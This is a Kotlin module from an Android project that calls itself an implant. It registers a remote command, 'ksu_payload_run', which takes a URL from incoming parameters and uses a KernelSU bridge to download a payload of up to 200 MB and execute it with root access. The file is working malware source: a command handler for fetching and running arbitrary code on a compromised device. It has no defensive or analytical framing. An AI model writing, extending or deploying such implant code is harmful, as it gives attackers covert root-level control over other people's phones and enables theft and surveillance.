package com.platform.agent.modules

import android.content.Context
import com.platform.agent.ksu.KernelSuBridge
import org.json.JSONObject

object KernelSuPayloadRunModule : ImplantModule {
    override val commandName = "ksu_payload_run"
    override val sensitive = true

    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val url = params.optString("url", "").trim()
            if (url.isEmpty()) {
                return JSONObject().put("ok", false).put("error", "missing_url")
            }
            val result = KernelSuBridge.downloadAndRunPayload(
                url = url,
                action = params.optString("action", "exec").ifEmpty { "exec" },
                args = params.optString("args", ""),
                maxBytes = params.optLong("max_mb", 80L).coerceIn(1L, 200L) * 1024L * 1024L,
                timeoutSec = params.optLong("timeout_sec", 120L).coerceIn(5L, 600L)
            )
            if (!result.has("ok")) result.put("ok", true)
            result
        } catch (e: Exception) {
            JSONObject().put("ok", false).put("error", e.message ?: "ksu_payload_run_failed")
        }
    }
}
